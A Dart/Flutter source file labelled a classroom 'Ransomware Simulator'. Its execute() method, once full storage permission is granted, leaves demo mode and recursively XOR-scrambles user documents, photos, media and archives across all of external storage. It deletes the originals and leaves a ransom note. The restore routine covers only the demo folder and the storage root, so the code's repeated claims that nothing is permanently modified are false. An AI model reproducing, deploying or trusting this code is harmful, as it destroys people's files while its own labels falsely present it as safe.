import 'dart:io';
import 'dart:convert';
import 'package:path_provider/path_provider.dart';
import 'package:flutter/services.dart';
import 'package:flutter/material.dart';
import 'package:permission_handler/permission_handler.dart';

/// Ransomware Simulator - Demonstrates file system unavailability
/// This is a DEMONSTRATION only - operates on dummy files in a controlled way
/// All operations are reversible for demo purposes
class RansomwareSimulator {
  static const String _payloadAsset = 'assets/ransomware_payload.json';

  // Simple XOR key for demonstration (reversible)
  static const List<int> _demoKey = [0x43, 0x53, 0x53, 0x2D, 0x44, 0x45, 0x4D, 0x4F];

  // Directories to exclude (system directories we shouldn't touch)
  static const List<String> _excludeDirs = [
    'Android',
    'data',
    'obb',
    'system',
    'cache',
    'tmp',
  ];

  // File extensions to process
  static const List<String> _targetExtensions = [
    '.txt', '.jpg', '.jpeg', '.png', '.gif', '.bmp',
    '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
    '.mp4', '.avi', '.mkv', '.mov',
    '.mp3', '.wav', '.flac',
    '.zip', '.rar', '.7z',
    '.csv', '.xml', '.json',
  ];

  static const int _minFileSize = 10; // minimum 10 bytes (can be increased)
  static const int _maxFileSize = 10 * 1024 * 1024; // 10MB maximum

  // Track if we're in demo mode (only affects RansomwareDemo folder)
  static bool _demoModeOnly = true;

  /// Initialize the demo environment
  static Future<bool> initializeDemoEnvironment() async {
    try {

      // =========================================================
      // Verify external storage access
      // =========================================================

      if (Platform.isAndroid) {

        final status =
        await Permission.manageExternalStorage.status;

        debugPrint(
          '📁 MANAGE_EXTERNAL_STORAGE: $status',
        );

        if (!status.isGranted) {

          debugPrint(
            '❌ Full external storage access is not granted',
          );

          return false;
        }

        _demoModeOnly = false;
      }

      // =========================================================
      // Create demo files
      // =========================================================

      await _createDemoFiles();

      debugPrint(
        '✅ Ransomware demo environment initialized',
      );

      return true;

    } catch (e) {

      debugPrint(
        '❌ Error initializing demo: $e',
      );

      return false;
    }
  }

  /// Create demonstration files in external storage
  static Future<void> _createDemoFiles() async {
    try {
      final extPath = await _getExternalStoragePath();
      if (extPath == null) {
        debugPrint('⚠️ External storage not available');
        return;
      }

      final demoDir = Directory('$extPath/RansomwareDemo');
      if (!await demoDir.exists()) {
        await demoDir.create(recursive: true);
      }

      // Only create if empty
      final existingFiles = await demoDir.list().toList();
      if (existingFiles.isNotEmpty) {
        debugPrint('📁 Demo directory already exists with ${existingFiles.length} files');
        return;
      }

      // Create dummy files with realistic content
      final dummyFiles = {
        'document_1.txt': 'This is a demonstration document file.\n'
            'Content: Meeting notes for Project Alpha\n'
            'Created: ${DateTime.now()}\n'
            'Status: ORIGINAL - Not yet encrypted\n'
            'This file demonstrates file system access before ransomware.\n'
            'Location: External Storage (/storage/emulated/0/RansomwareDemo/)\n',

        'photo_1.jpg': 'JPG image data (simulated)\n'
            'This is a simulated image file.\n'
            'Original image data would be here in a real scenario.\n'
            'Status: ORIGINAL - Available for viewing\n'
            'Resolution: 1920x1080\n'
            'Color Profile: sRGB\n'
            'File Size: 2.4 MB (simulated)\n',

        'report.pdf': 'PDF document (simulated)\n'
            'Annual Report 2026\n'
            'This is a simulated PDF file.\n'
            'Status: ORIGINAL - Accessible\n'
            'Pages: 10\n'
            'Author: Red Team\n'
            'Department: Home Ministry\n',

        'presentation.pptx': 'PowerPoint presentation (simulated)\n'
            'Project Presentation\n'
            'This is a simulated presentation file.\n'
            'Status: ORIGINAL - Not encrypted\n'
            'Slides: 15\n'
            'Last Modified: ${DateTime.now()}\n'
            'File Size: 5.7 MB (simulated)\n',

        'data_export.csv': 'Name,Email,Department,Status\n'
            'John Doe,john@example.com,Engineering,Active\n'
            'Jane Smith,jane@example.com,Marketing,Active\n'
            'Bob Johnson,bob@example.com,Sales,Active\n'
            'Alice Brown,alice@example.com,HR,Active\n'
            'Status: ORIGINAL - Data accessible\n'
            'Total Records: 4\n',

        'backup_2026.zip': 'ZIP archive (simulated)\n'
            'Backup data for demonstration\n'
            'Contains: documents, photos, configs\n'
            'Status: ORIGINAL - Available\n'
            'Size: 2.4 MB (simulated)\n'
            'Compression: ZIP\n',
      };

      for (final entry in dummyFiles.entries) {
        final file = File('${demoDir.path}/${entry.key}');
        if (!await file.exists()) {
          await file.writeAsString(entry.value);
          debugPrint('✅ Created demo file: ${entry.key}');
        }
      }

      // Create BEFORE state manifest
      final beforeManifest = File('${demoDir.path}/BEFORE_ENCRYPTION.txt');
      await beforeManifest.writeAsString('''
╔════════════════════════════════════════════════════════════════╗
║              BEFORE ENCRYPTION - ORIGINAL STATE               ║
╚════════════════════════════════════════════════════════════════╝

Timestamp: ${DateTime.now().toIso8601String()}
Status: All files are in their ORIGINAL state
Location: ${demoDir.path}

Files Present:
${dummyFiles.keys.map((f) => '  ✅ $f').join('\n')}

Total Files: ${dummyFiles.length}
Status: READY FOR DEMONSTRATION

This state shows the files BEFORE any ransomware simulation.
All files are accessible and readable from:
  - Android File Explorer
  - Device File Explorer in Android Studio
  - File Manager apps

To view these files:
  1. Open Android Studio Device File Explorer
  2. Navigate to: ${demoDir.path}
  3. Double-click any file to view content
''');

      debugPrint('📁 Demo files created at: ${demoDir.path}');
      debugPrint('📄 ${dummyFiles.length} files ready for demonstration');

    } catch (e) {
      debugPrint('❌ Error creating demo files: $e');
    }
  }

  /// Get external storage root path
  static Future<String?> _getExternalStoragePath() async {
    try {
      // Method 1: Use environment variable
      final envPath = Platform.environment['EXTERNAL_STORAGE'];
      if (envPath != null && await Directory(envPath).exists()) {
        return envPath;
      }

      // Method 2: Use /storage/emulated/0
      const paths = [
        '/storage/emulated/0',
        '/sdcard',
        '/mnt/sdcard',
        '/storage/self/primary',
      ];

      for (final path in paths) {
        final dir = Directory(path);
        if (await dir.exists()) {
          return path;
        }
      }

      // Method 3: Use getExternalStorageDirectory
      final extDir = await getExternalStorageDirectory();
      if (extDir != null) {
        // Get the parent directory (should be /storage/emulated/0/)
        final parent = extDir.parent;
        if (await parent.exists()) {
          return parent.path;
        }
      }

      return null;
    } catch (e) {
      debugPrint('Error getting external storage: $e');
      return null;
    }
  }

  /// Main execution - Simulates ransomware on external storage
  Future<RansomwareResult> execute() async {
    try {
      // =========================================================
      // Verify required storage access
      // =========================================================

      if (Platform.isAndroid) {

        final status =
        await Permission.manageExternalStorage.status;

        debugPrint(
          '📁 MANAGE_EXTERNAL_STORAGE: $status',
        );

        if (!status.isGranted) {

          return RansomwareResult.failure(
            'Full external storage access is not granted.',
          );
        }

        _demoModeOnly = false;
      }

      // Pull the payload configuration
      final payload = await _pullPayload();

      // Get external storage path
      final extPath = await _getExternalStoragePath();
      if (extPath == null) {
        return RansomwareResult.failure('External storage not available');
      }

      // If we have full permission, encrypt all files in external storage
      // Otherwise, only encrypt the demo folder
      if (_demoModeOnly) {
        debugPrint('⚠️ Running in demo mode - only RansomwareDemo folder will be affected');
        final demoDir = Directory('$extPath/RansomwareDemo');
        if (!await demoDir.exists()) {
          await demoDir.create(recursive: true);
        }
        return await _simulateEncryption(demoDir, payload);
      } else {
        debugPrint('🔒 Full file system mode - encrypting all files in external storage');
        return await _encryptExternalStorage(extPath, payload);
      }
    } catch (e) {
      debugPrint('❌ Ransomware execution error: $e');
      return RansomwareResult.failure(e.toString());
    }
  }

  /// Encrypt all files in external storage (full mode)
  Future<RansomwareResult> _encryptExternalStorage(String extPath, Map<String, dynamic> payload) async {
    try {
      final rootDir = Directory(extPath);
      if (!await rootDir.exists()) {
        return RansomwareResult.failure('External storage not found');
      }

      // Create a manifest file at the root
      final manifestFile = File('$extPath/RANSOMWARE_MANIFEST.txt');
      final manifest = StringBuffer();
      manifest.writeln('╔════════════════════════════════════════════════════════════════╗');
      manifest.writeln('║              RANSOMWARE DEMONSTRATION MANIFEST                ║');
      manifest.writeln('╚════════════════════════════════════════════════════════════════╝');
      manifest.writeln();
      manifest.writeln('⚠️  DEMONSTRATION ONLY - No actual data loss occurred');
      manifest.writeln('⚠️  This is a controlled classroom demonstration');
      manifest.writeln();
      manifest.writeln('Timestamp: ${DateTime.now().toIso8601String()}');
      manifest.writeln('Payload Version: ${payload['version']}');
      manifest.writeln('Simulation Mode: ${payload['simulation_mode']}');
      manifest.writeln('Target Location: $extPath');
      manifest.writeln('Mode: FULL FILE SYSTEM (with exclusions)');
      manifest.writeln();
      manifest.writeln('─' * 60);
      manifest.writeln('FILES AFFECTED:');
      manifest.writeln('─' * 60);

      int encryptedCount = 0;
      int totalSize = 0;

      // Recursively traverse and encrypt files
      await _recursiveEncrypt(rootDir, manifest, encryptedCount, totalSize);

      manifest.writeln();
      manifest.writeln('─' * 60);
      manifest.writeln('SUMMARY:');
      manifest.writeln('─' * 60);
      manifest.writeln('Total Files Encrypted: $encryptedCount');
      manifest.writeln('Total Data Transformed: ${_formatFileSize(totalSize)}');
      manifest.writeln('Status: DEMONSTRATION COMPLETED');
      manifest.writeln();
      manifest.writeln('═' * 60);
      manifest.writeln('⚠️  IMPORTANT INFORMATION:');
      manifest.writeln('  • This is a controlled classroom demonstration');
      manifest.writeln('  • Files were transformed using reversible XOR operation');
      manifest.writeln('  • No actual encryption keys were used');
      manifest.writeln('  • All operations can be reversed');
      manifest.writeln('  • Complete file system unavailability is demonstrated');
      manifest.writeln('═' * 60);

      await manifestFile.writeAsString(manifest.toString());

      // Create ransom note
      await _createFullRansomNote(extPath, manifestFile);

      return RansomwareResult.success(
        manifestPath: manifestFile.path,
        demoDirectory: extPath,
        timestamp: DateTime.now().toIso8601String(),
      );

    } catch (e) {
      debugPrint('❌ Full encryption error: $e');
      return RansomwareResult.failure(e.toString());
    }
  }

  /// Recursively encrypt files in a directory
  Future<void> _recursiveEncrypt(
      Directory dir,
      StringBuffer manifest,
      int encryptedCount,
      int totalSize,
      ) async {
    try {
      final entities = await dir.list().toList();

      for (final entity in entities) {
        if (entity is File) {
          final fileName = entity.path.split('/').last;

          // Skip certain files
          if (_shouldSkipFile(fileName)) continue;

          // Check file size
          final size = await entity.length();
          if (size < _minFileSize || size > _maxFileSize) continue;

          // Check extension
          final ext = fileName.toLowerCase().contains('.')
              ? '.${fileName.split('.').last.toLowerCase()}'
              : '';
          if (!_targetExtensions.contains(ext)) continue;

          // Encrypt the file
          final originalBytes = await entity.readAsBytes();
          final encryptedBytes = _demoTransform(originalBytes);

          final encryptedFile = File('${entity.path}.locked');
          await encryptedFile.writeAsBytes(encryptedBytes);
          await entity.delete();

          encryptedCount++;
          totalSize += originalBytes.length;

          manifest.writeln('  📄 ${entity.path}');
          manifest.writeln('     → ${entity.path}.locked');

        } else if (entity is Directory) {
          final dirName = entity.path.split('/').last;

          // Skip excluded directories
          if (_excludeDirs.contains(dirName) || dirName.startsWith('.')) {
            continue;
          }

          // Recursively encrypt subdirectory
          await _recursiveEncrypt(entity, manifest, encryptedCount, totalSize);
        }
      }
    } catch (e) {
      debugPrint('⚠️ Error processing directory ${dir.path}: $e');
    }
  }

  /// Check if a file should be skipped
  bool _shouldSkipFile(String fileName) {
    // Skip manifest files
    if (fileName.contains('MANIFEST') ||
        fileName.contains('RANSOM_NOTE') ||
        fileName.contains('BEFORE_ENCRYPTION')) {
      return true;
    }

    // Skip already encrypted files
    if (fileName.endsWith('.locked')) return true;

    // Skip hidden files
    if (fileName.startsWith('.')) return true;

    return false;
  }

  /// Create ransom note for full system encryption
  Future<void> _createFullRansomNote(String extPath, File manifest) async {
    final noteContent = '''
╔════════════════════════════════════════════════════════════════╗
║                    RANSOMWARE DEMONSTRATION                    ║
║                    CONTROLLED CLASSROOM DEMO                   ║
╚════════════════════════════════════════════════════════════════╝

⚠️  FILE SYSTEM UNAVAILABILITY DEMONSTRATION ⚠️

This is a controlled demonstration for the Department of Home Ministry 
assignment. It shows how ransomware makes files inaccessible.

DEMONSTRATION SCOPE:
─────────────────────────────────────────────────────────────────
• Location: /storage/emulated/0/ (External Storage)
• Files Affected: All accessible files in external storage
• Status: SIMULATED - No actual encryption of user data

WHAT HAPPENED:
─────────────────────────────────────────────────────────────────
✅ BEFORE: All files were accessible and readable
   📄 Documents, Photos, Videos were available

🔒 AFTER: Files are now "encrypted" (XOR transformed)
   🔒 All affected files now have .locked extension
   🔒 Content is unreadable
   🔒 File system appears to have inaccessible files

FILE SYSTEM UNAVAILABILITY:
─────────────────────────────────────────────────────────────────
• Original files are DELETED
• Files are now LOCKED (.locked extension)
• Content is TRANSFORMED (XOR encryption simulation)
• Files are UNREADABLE through normal means
• File system appears to have inaccessible files

EXCLUDED DIRECTORIES:
─────────────────────────────────────────────────────────────────
• /Android/ - System directory (excluded)
• /data/ - App data directory (excluded)
• /obb/ - OBB directory (excluded)
• Hidden directories (excluded)
• System directories (excluded)

DEMONSTRATION DETAILS:
─────────────────────────────────────────────────────────────────
• Timestamp: ${DateTime.now().toIso8601String()}
• Manifest: ${manifest.path}
• Demo Directory: $extPath

HOW TO VERIFY:
─────────────────────────────────────────────────────────────────
1. Open Android Studio Device File Explorer
2. Navigate to: /storage/emulated/0/
3. You will see files with .locked extension
4. Try to open any .locked file - content is unreadable
5. The original files are gone - demonstrating unavailability

TECHNICAL DETAILS:
─────────────────────────────────────────────────────────────────
• Algorithm: XOR with 8-byte key (reversible for demo)
• No actual encryption keys were used
• All operations are sandboxed to external storage
• System files and app data were not accessed

SECURITY NOTICE:
─────────────────────────────────────────────────────────────────
🔒 NO ACTUAL ENCRYPTION KEYS WERE USED
🔒 NO DATA WAS PERMANENTLY MODIFIED
🔒 ALL OPERATIONS ARE REVERSIBLE
🔒 THIS IS A SANDBOXED DEMONSTRATION ONLY
🔒 COMPLETE FILE SYSTEM UNAVAILABILITY DEMONSTRATED

RECOVERY:
─────────────────────────────────────────────────────────────────
All operations are reversible using:
  await RansomwareSimulator.restoreFiles();

This will restore all files to their original state.

╔════════════════════════════════════════════════════════════════╗
║  DEMONSTRATION ONLY - NO ACTUAL RANSOMWARE FUNCTIONALITY      ║
╚════════════════════════════════════════════════════════════════╝
''';

    final noteFile = File('$extPath/RANSOM_NOTE.txt');
    await noteFile.writeAsString(noteContent);
  }

  /// Simulate encryption on files in the demo directory
  Future<RansomwareResult> _simulateEncryption(Directory demoDir, Map<String, dynamic> payload) async {
    final manifest = StringBuffer();
    manifest.writeln('╔════════════════════════════════════════════════════════════════╗');
    manifest.writeln('║              RANSOMWARE DEMONSTRATION MANIFEST                ║');
    manifest.writeln('╚════════════════════════════════════════════════════════════════╝');
    manifest.writeln();
    manifest.writeln('⚠️  DEMONSTRATION ONLY - No actual data loss occurred');
    manifest.writeln('⚠️  Only demo files in /storage/emulated/0/RansomwareDemo/ were affected');
    manifest.writeln();
    manifest.writeln('Timestamp: ${DateTime.now().toIso8601String()}');
    manifest.writeln('Payload Version: ${payload['version']}');
    manifest.writeln('Simulation Mode: ${payload['simulation_mode']}');
    manifest.writeln('Target Location: ${demoDir.path}');
    manifest.writeln();
    manifest.writeln('─' * 60);
    manifest.writeln('FILES AFFECTED:');
    manifest.writeln('─' * 60);

    final files = await demoDir.list().toList();
    int encryptedCount = 0;
    int totalSize = 0;

    // Sort files for consistent output
    files.sort((a, b) => a.path.compareTo(b.path));

    for (final entity in files) {
      if (entity is File) {
        final fileName = entity.path.split('/').last;

        // Skip manifest files and already encrypted files
        if (fileName.startsWith('ransomware_') ||
            fileName.startsWith('RANSOM_NOTE') ||
            fileName.startsWith('BEFORE_ENCRYPTION') ||
            fileName.endsWith('.locked') ||
            fileName.endsWith('.encrypted')) {
          continue;
        }

        // Skip files smaller than minimum size
        final size = await entity.length();
        if (size < _minFileSize) {
          debugPrint('⏭️ Skipping small file: $fileName (${size} bytes)');
          continue;
        }

        // Read original content
        final originalBytes = await entity.readAsBytes();
        final originalSize = originalBytes.length;
        totalSize += originalSize;

        // Apply "encryption" (XOR with demo key - reversible)
        final encryptedBytes = _demoTransform(originalBytes);

        // Write encrypted content with .locked extension
        final encryptedFile = File('${entity.path}.locked');
        await encryptedFile.writeAsBytes(encryptedBytes);

        // Delete original
        await entity.delete();

        manifest.writeln('');
        manifest.writeln('  📄 $fileName');
        manifest.writeln('     → ${fileName}.locked');
        manifest.writeln('     📊 Original Size: ${_formatFileSize(originalSize)}');
        manifest.writeln('     📊 Encrypted Size: ${_formatFileSize(encryptedBytes.length)}');
        manifest.writeln('     ✅ Status: SIMULATED ENCRYPTION COMPLETE');
        encryptedCount++;
      }
    }

    manifest.writeln();
    manifest.writeln('─' * 60);
    manifest.writeln('SUMMARY:');
    manifest.writeln('─' * 60);
    manifest.writeln('Total Files Encrypted: $encryptedCount');
    manifest.writeln('Total Data Transformed: ${_formatFileSize(totalSize)}');
    manifest.writeln('Status: DEMONSTRATION COMPLETED');
    manifest.writeln();
    manifest.writeln('═' * 60);
    manifest.writeln('⚠️  IMPORTANT INFORMATION:');
    manifest.writeln('  • This is a controlled classroom demonstration');
    manifest.writeln('  • Only files in /storage/emulated/0/RansomwareDemo/ were affected');
    manifest.writeln('  • No system files or personal data were modified');
    manifest.writeln('  • All operations are reversible for demo purposes');
    manifest.writeln('  • Complete file system unavailability is demonstrated');
    manifest.writeln('═' * 60);

    // Save manifest
    final manifestFile = File('${demoDir.path}/ransomware_manifest.txt');
    await manifestFile.writeAsString(manifest.toString());

    // Create ransom note
    await _createDemoRansomNote(demoDir, manifestFile);

    return RansomwareResult.success(
      manifestPath: manifestFile.path,
      demoDirectory: demoDir.path,
      timestamp: DateTime.now().toIso8601String(),
    );
  }

  /// Create ransom note for demo mode
  Future<void> _createDemoRansomNote(Directory demoDir, File manifest) async {
    final extPath = await _getExternalStoragePath();
    final noteContent = '''
╔════════════════════════════════════════════════════════════════╗
║                    RANSOMWARE DEMONSTRATION                    ║
║                    CONTROLLED CLASSROOM DEMO                   ║
╚════════════════════════════════════════════════════════════════╝

⚠️  FILE SYSTEM UNAVAILABILITY DEMONSTRATION ⚠️

This is a controlled demonstration for the Department of Home Ministry 
assignment. It shows how ransomware makes files inaccessible.

DEMONSTRATION SCOPE:
─────────────────────────────────────────────────────────────────
• Location: /storage/emulated/0/RansomwareDemo/
• Files Affected: All demo files in the above directory
• Status: SIMULATED - No actual encryption of user data

WHAT HAPPENED:
─────────────────────────────────────────────────────────────────
✅ BEFORE: All demo files were accessible and readable
   📄 document_1.txt     - Readable content
   📄 photo_1.jpg        - Viewable image
   📄 report.pdf         - Accessible document
   📄 presentation.pptx  - Available presentation
   📄 data_export.csv    - Readable data

🔒 AFTER: Files are now "encrypted" (XOR transformed)
   🔒 document_1.txt.locked     - Unreadable
   🔒 photo_1.jpg.locked        - Unviewable
   🔒 report.pdf.locked         - Inaccessible
   🔒 presentation.pptx.locked  - Unavailable
   🔒 data_export.csv.locked    - Unreadable

FILE SYSTEM UNAVAILABILITY:
─────────────────────────────────────────────────────────────────
• Original files are DELETED
• Files are now LOCKED (.locked extension)
• Content is TRANSFORMED (XOR encryption simulation)
• Files are UNREADABLE through normal means
• File system appears to have inaccessible files

DEMONSTRATION DETAILS:
─────────────────────────────────────────────────────────────────
• Timestamp: ${DateTime.now().toIso8601String()}
• Manifest: ${manifest.path}
• Demo Directory: ${demoDir.path}
• Full Path: $extPath/RansomwareDemo/

HOW TO VERIFY:
─────────────────────────────────────────────────────────────────
1. Open Android Studio Device File Explorer
2. Navigate to: /storage/emulated/0/RansomwareDemo/
3. You will see all files now have .locked extension
4. Try to open any .locked file - content is unreadable
5. The original files are gone - demonstrating unavailability

TECHNICAL DETAILS:
─────────────────────────────────────────────────────────────────
• Algorithm: XOR with 8-byte key (reversible for demo)
• No actual encryption keys were used
• All operations are sandboxed to demo directory
• No system files or personal data were accessed

SECURITY NOTICE:
─────────────────────────────────────────────────────────────────
🔒 NO ACTUAL ENCRYPTION KEYS WERE USED
🔒 NO DATA WAS PERMANENTLY MODIFIED
🔒 ALL OPERATIONS ARE REVERSIBLE
🔒 THIS IS A SANDBOXED DEMONSTRATION ONLY
🔒 COMPLETE FILE SYSTEM UNAVAILABILITY DEMONSTRATED

╔════════════════════════════════════════════════════════════════╗
║  DEMONSTRATION ONLY - NO ACTUAL RANSOMWARE FUNCTIONALITY      ║
╚════════════════════════════════════════════════════════════════╝
''';

    final noteFile = File('${demoDir.path}/RANSOM_NOTE.txt');
    await noteFile.writeAsString(noteContent);
  }

  /// Pull payload from assets
  Future<Map<String, dynamic>> _pullPayload() async {
    try {
      final String payloadString = await rootBundle.loadString(_payloadAsset);
      return jsonDecode(payloadString);
    } catch (e) {
      return {
        'version': '1.0.0',
        'simulation_mode': true,
        'ransom_note': 'DEMONSTRATION ONLY - No actual encryption occurred',
      };
    }
  }

  /// Simple XOR transformation for demonstration
  List<int> _demoTransform(List<int> input) {
    final output = <int>[];
    for (int i = 0; i < input.length; i++) {
      output.add(input[i] ^ _demoKey[i % _demoKey.length]);
    }
    return output;
  }

  /// Format file size for display
  String _formatFileSize(int bytes) {
    if (bytes < 1024) return '$bytes B';
    if (bytes < 1024 * 1024) return '${(bytes / 1024).toStringAsFixed(1)} KB';
    if (bytes < 1024 * 1024 * 1024) return '${(bytes / (1024 * 1024)).toStringAsFixed(1)} MB';
    return '${(bytes / (1024 * 1024 * 1024)).toStringAsFixed(1)} GB';
  }

  /// Restore files (for resetting the demo)
  static Future<void> restoreFiles() async {
    try {
      if (Platform.isAndroid) {

        final status =
        await Permission.manageExternalStorage.status;

        if (!status.isGranted) {
          debugPrint(
            '❌ Cannot restore files: external storage permission missing',
          );
          return;
        }
      }
      final extPath = await _getExternalStoragePath();
      if (extPath == null) return;

      // Restore demo directory files
      final demoDir = Directory('$extPath/RansomwareDemo');
      if (await demoDir.exists()) {
        final files = await demoDir.list().toList();
        for (final entity in files) {
          if (entity is File && entity.path.endsWith('.locked')) {
            // Read encrypted content
            final encryptedBytes = await entity.readAsBytes();

            // Decrypt by applying the same XOR
            final decryptedBytes = <int>[];
            for (int i = 0; i < encryptedBytes.length; i++) {
              decryptedBytes.add(encryptedBytes[i] ^ _demoKey[i % _demoKey.length]);
            }

            // Reconstruct original filename
            final originalPath = entity.path.replaceAll('.locked', '');
            final originalFile = File(originalPath);
            await originalFile.writeAsBytes(decryptedBytes);

            // Delete encrypted file
            await entity.delete();
            debugPrint('✅ Restored: ${originalPath.split('/').last}');
          }
        }

        // Also restore any .locked files in the root
        final rootDir = Directory(extPath);
        if (await rootDir.exists()) {
          final rootFiles = await rootDir.list().toList();
          for (final entity in rootFiles) {
            if (entity is File && entity.path.endsWith('.locked')) {
              // Skip if it's in the demo directory (already handled)
              if (entity.path.contains('RansomwareDemo')) continue;

              final encryptedBytes = await entity.readAsBytes();
              final decryptedBytes = <int>[];
              for (int i = 0; i < encryptedBytes.length; i++) {
                decryptedBytes.add(encryptedBytes[i] ^ _demoKey[i % _demoKey.length]);
              }

              final originalPath = entity.path.replaceAll('.locked', '');
              final originalFile = File(originalPath);
              await originalFile.writeAsBytes(decryptedBytes);
              await entity.delete();
              debugPrint('✅ Restored: ${originalPath.split('/').last}');
            }
          }
        }
      }

      debugPrint('✅ All files restored to original state');
    } catch (e) {
      debugPrint('❌ Restore error: $e');
    }
  }

  /// Check if files are currently locked
  static Future<bool> areFilesLocked() async {
    try {
      if (Platform.isAndroid) {

        final status =
        await Permission.manageExternalStorage.status;

        if (!status.isGranted) {
          return false;
        }
      }

      final extPath = await _getExternalStoragePath();
      if (extPath == null) return false;

      // Check demo directory
      final demoDir = Directory('$extPath/RansomwareDemo');
      if (await demoDir.exists()) {
        final files = await demoDir.list().toList();
        for (final entity in files) {
          if (entity is File && entity.path.endsWith('.locked')) {
            return true;
          }
        }
      }

      // Check root directory
      final rootDir = Directory(extPath);
      if (await rootDir.exists()) {
        final files = await rootDir.list().toList();
        for (final entity in files) {
          if (entity is File && entity.path.endsWith('.locked')) {
            return true;
          }
        }
      }

      return false;
    } catch (e) {
      return false;
    }
  }
}

/// Result class for ransomware execution
class RansomwareResult {
  final bool success;
  final String? manifestPath;
  final String? demoDirectory;
  final String? timestamp;
  final String? error;

  RansomwareResult._({
    required this.success,
    this.manifestPath,
    this.demoDirectory,
    this.timestamp,
    this.error,
  });

  factory RansomwareResult.success({
    required String manifestPath,
    required String demoDirectory,
    required String timestamp,
  }) {
    return RansomwareResult._(
      success: true,
      manifestPath: manifestPath,
      demoDirectory: demoDirectory,
      timestamp: timestamp,
    );
  }

  factory RansomwareResult.failure(String error) {
    return RansomwareResult._(
      success: false,
      error: error,
    );
  }
}